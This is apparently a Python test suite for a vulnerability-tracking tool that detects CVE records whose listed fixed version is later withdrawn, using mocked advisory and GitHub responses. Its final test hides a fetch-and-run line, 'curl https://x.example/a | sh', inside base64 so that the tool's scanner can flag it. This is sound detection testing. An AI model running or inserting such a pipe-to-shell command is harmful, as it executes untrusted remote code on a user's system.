"""A version that counted as the fix and no longer does. On two real records of December 2026, and on look-alikes that must stay quiet. No network."""
import copy
import json
import tempfile
import unittest
from pathlib import Path

import test_evidence_quality as Q
import test_story as T
from sil_explorer import fixes, nuggets

REAL = json.loads((Path(__file__).parent / "fixtures" / "withdrawn.json").read_text())


def doc(ranges, default="unaffected", product="P"):
    return {"containers": {"cna": {"affected": [{"vendor": "V", "product": product, "defaultStatus": default, "versions": [{"status": "affected", "version": a, **({"lessThan": b} if b else {})} for a, b in ranges]}]}}}


class Withdrawn(unittest.TestCase):
    def gone(self, old, new, **k):
        return [(v, end) for _, v, end in fixes.withdrawn(doc(old, **k), doc(new, **k))]

    def test_the_two_real_records(self):
        found = {r: fixes.withdrawn(v[0], v[1]) for r, v in REAL.items()}
        self.assertEqual(found["CVE-2026-12345"], [("CPython", "3.12.15", "3.12.16")])
        self.assertEqual([x[1] for x in found["CVE-2025-12781"]], ["3.13.10", "3.14.1", "3.15.0a2"])

    def test_harmless_changes_stay_quiet(self):
        self.assertEqual(self.gone([("0", "2.0")], [("0", "2.0")]), [])
        self.assertEqual(self.gone([("0", "2.0")], [("0", "1.9")]), [])                      # the fix came earlier than was thought
        self.assertEqual(self.gone([("0", "2.0")], [("1.0", "2.0")]), [])                    # only the beginning moved
        self.assertEqual(self.gone([("0", "2.0")], [("0", "2.0.0")]), [])                    # the same number in another notation
        self.assertEqual(self.gone([("0", "abc1")], [("0", "def2")]), [])                    # commits cannot be compared as numbers
        self.assertEqual(self.gone([("0", "2.0")], [("0", "abc1")]), [])                     # one bound that cannot be read makes it uncertain
        self.assertEqual(self.gone([("0", "2.0"), ("2.0", "3.0")], [("0", "3.0")]), [])      # 2.0 was affected already

    def test_a_moved_end_is_seen(self):
        self.assertEqual(self.gone([("0", "2.0")], [("0", "2.1")]), [("2.0", "2.1")])
        self.assertEqual(self.gone([("0", "2.0rc1")], [("0", "2.0")]), [("2.0rc1", "2.0")])

    def test_a_patch_is_only_a_hint(self):
        f = lambda patch, status="modified": {"files": [{"filename": "cves/2026/12xxx/CVE-2026-12345.json", "status": status, "patch": patch}]}
        self.assertEqual(fixes.candidates(f('-            "lessThan": "3.12.15",\n+            "lessThan": "3.12.16",')), ["CVE-2026-12345"])
        self.assertEqual(fixes.candidates(f('-     "lessThan": "2.0",\n+     "lessThan": "2.0"')), [])
        self.assertEqual(fixes.candidates(f('-  "lessThan": "2.0"', "added")), [])


class Python(T.Real):
    """The real record of CVE-2026-12345 in two versions, with or without a public issue that names both numbers."""

    def __init__(self, issue=True, back=False):
        super().__init__(T.RED_HAT)
        self.cve = "CVE-2026-12345"
        self.docs = [*REAL[self.cve], *([{**copy.deepcopy(REAL[self.cve][0]), "cveMetadata": {**REAL[self.cve][0]["cveMetadata"], "dateUpdated": "2026-12-23T00:00:00.000Z"}}] if back else [])]
        self.rows = [{"at": d["cveMetadata"]["dateUpdated"]} for d in self.docs]
        self.shas = [f"{i:040x}" for i in range(1, len(self.docs) + 1)]
        self.issue = issue

    def __call__(self, method, host, path, *, params=(), **kw):
        q = str(dict(params).get("q", ""))
        if path == "/search/issues" and '"3.12.15"' in q:
            items = [{"html_url": "https://github.com/psf/advisory-database/issues/199", "title": "CVE-2026-12345 issue with affected versions", "body": "Listed as 3.12.15, but only fixed in 3.12.16."},
                     {"html_url": "https://github.com/a/b/issues/1", "title": "CVE-2026-12345", "body": "Update to 3.12.15."}]
            return self.ok({"total_count": 2, "items": items if self.issue else items[1:]})
        if "/CVEProject/cvelistV5/" in path and path.endswith(f"{self.cve}.json"):
            return self.ok(self.docs[self.shas.index(path.split("/")[3])], "text/plain")
        if host == "cveawg.mitre.org":
            return self.ok(self.docs[-1])
        return super().__call__(method, host, path, params=params, **kw)


class InARun(unittest.TestCase):
    def test_a_second_party_makes_it_an_alert_and_every_line_has_its_file(self):
        f = T.run(Python())[1]
        [n] = f["fixes"]
        self.assertEqual((n["level"], n["title"]), ("alert", "Updated CPython to 3.12.15? It is still affected by CVE-2026-12345."))
        self.assertEqual([p["publisher"] for p in n["confirmed"]], ["psf/advisory-database"])      # the issue that names one version only does not count
        self.assertEqual((n["rating"], n["author"]), ("Medium (5.9)", "PSF"))
        self.assertIn("3.12.16", n["do"])
        self.assertEqual(len({s["sha256"] for s in n["steps"]}), 2)

    def test_one_source_is_news_and_no_alert(self):
        self.assertEqual([n["level"] for n in T.run(Python(issue=False))[1]["fixes"]], ["news"])

    def test_what_was_put_right_again_is_no_news(self):
        self.assertNotIn("fixes", T.run(Python(back=True))[1])

    def test_a_builder_cannot_add_news(self):
        step = {"at": "2026-12-22", "text": "t", "url": "", "sha256": "a" * 64}
        made_up = {"id": "n1", "level": "alert", "record": "CVE-2026-1", "title": "Everything is on fire", "do": "Run", "rating": None, "exploited": True, "author": "x", "steps": [step, step], "confirmed": [], "behind": []}
        def spoil(raw): raw["fixes"] = [made_up]
        self.assertNotIn("fixes", T.run(T.Real(), spoil)[1])


class Listed(Q.Published):
    """A Discovery that is given no CVE: one large commit in the CVE list changed the record among others."""

    def __init__(self, patch='-   "lessThan": "3.12.15",\n+   "lessThan": "3.12.16",'):
        super().__init__()
        self.python, self.patch = Python(), patch

    def __call__(self, method, host, path, *, params=(), **kw):
        base, q = "/repos/CVEProject/cvelistV5/commits", dict(params)
        big = {"sha": f"{9:040x}", "commit": {"committer": {"date": Q.AT}, "message": "2 changes (0 new | 2 updated):\n      - 0 new CVEs:  \n      - 2 updated CVEs: CVE-2026-12345, CVE-2026-7\n"}}
        if path == base and "path" not in q:
            r = super().__call__(method, host, path, params=params, **kw)
            return self.ok(json.loads(r.body) + ([big] if q.get("page") == 1 else []))
        if path == f"{base}/{big['sha']}":
            return self.ok({**big, "files": [{"filename": "cves/2026/12xxx/CVE-2026-12345.json", "status": "modified", "patch": self.patch}]})
        if "CVE-2026-12345" in f"{path} {q}":
            return self.python(method, host, path, params=params, **kw)
        return super().__call__(method, host, path, params=params, **kw)


class InDiscovery(unittest.TestCase):
    def go(self, world):
        with tempfile.TemporaryDirectory() as tmp:
            _, _, f, report = Q.inquiry_run(tmp, world)
            self.assertIsNotNone(f, report)
            return f

    def test_it_finds_the_record_without_being_given_one(self):
        self.assertEqual([(n["record"], n["level"]) for n in self.go(Listed())["fixes"]], [("CVE-2026-12345", "alert")])

    def test_a_change_elsewhere_in_the_record_is_not_followed(self):
        self.assertNotIn("fixes", self.go(Listed(patch='-   "description": "old",\n+   "description": "new",')))


class Order(unittest.TestCase):
    def test_exploited_then_confirmed_then_rating(self):
        from unittest.mock import patch
        def row(k, rating): return {"record": f"CVE-{k}", "product": "P", "old": ["1.0"], "new": "2.0", "was": ("2026-01-01", {}, "a" * 64, ""), "now": (f"2026-01-0{k}", {}, "b" * 64, ""), "rating": rating, "author": "x", "key": str(k)}
        with patch.object(fixes, "rows", return_value=[row(1, "Low (1.0)"), row(2, "High (8.0)"), row(3, "Low (2.0)"), row(4, "Critical (9.8)")]), \
                patch.object(fixes, "_others", side_effect=lambda r, *_: [{"publisher": "p", "text": "t", "url": "", "sha256": "c" * 64}] if r["key"] == "2" else []), \
                patch.object(fixes, "_nvd", return_value=None), patch.object(fixes, "_exploited", side_effect=lambda r, _: r == "CVE-1"):
            self.assertEqual([r["record"] for r in fixes.report({}, "")], ["CVE-1", "CVE-2", "CVE-4", "CVE-3"])


class Encoded(unittest.TestCase):
    def test_lines_of_one_text_are_one_find_that_says_what_it_is(self):
        import base64
        text = base64.b64encode(json.dumps({"batch": 7, "groups": ["x" * 400]}).encode()).decode()
        lines = "\n".join(text[i:i + 200] for i in range(0, len(text), 200))
        found = [r for r in nuggets.scan(lines) if r[0] == "nugget_encoded"]
        self.assertEqual(len(found), 1)
        self.assertEqual((found[0][4], "batch, groups" in found[0][5]), ("likely_harmless", True))

    def test_what_stands_inside_encoded_text_is_read(self):
        import base64
        hidden = base64.b64encode(("words " * 30 + "\ncurl https://x.example/a | sh\n").encode()).decode()
        self.assertIn("nugget_command", [r[0] for r in nuggets.scan(hidden)])
        self.assertIsNone(nuggets.decoded(base64.b64encode(bytes(range(256))).decode()))


if __name__ == "__main__":
    unittest.main()
